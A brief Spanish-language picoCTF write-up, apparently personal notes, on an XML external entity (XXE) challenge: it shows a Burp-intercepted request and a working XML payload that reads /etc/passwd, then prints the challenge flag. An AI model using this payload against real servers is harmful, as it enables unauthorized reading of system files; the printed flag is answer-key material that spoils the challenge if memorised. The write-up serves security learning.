Aca tenemos una web basica. No se puede interactuar mucho mas que por unos botones "details".
Si analizamos la request esa con burpsuite veremos que al poner un id invalido nos aparece esa respuesta
![[Pasted image 20251025012041.png]]

Con esto podemos intentar ver si no esta sanitizado el input, probamos por ejemplo poner 
```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<data>
<ID>
&xxe;
</ID>
</data>
```

Basicamente creamos esa variable xxe que nos traera la info del etc/passwd, y vemos que trae bien la info

![[Pasted image 20251025012210.png]]
Con esto obtenemos la flag
```
picoCTF{XML_3xtern@l_3nt1t1ty_e79a75d4}
```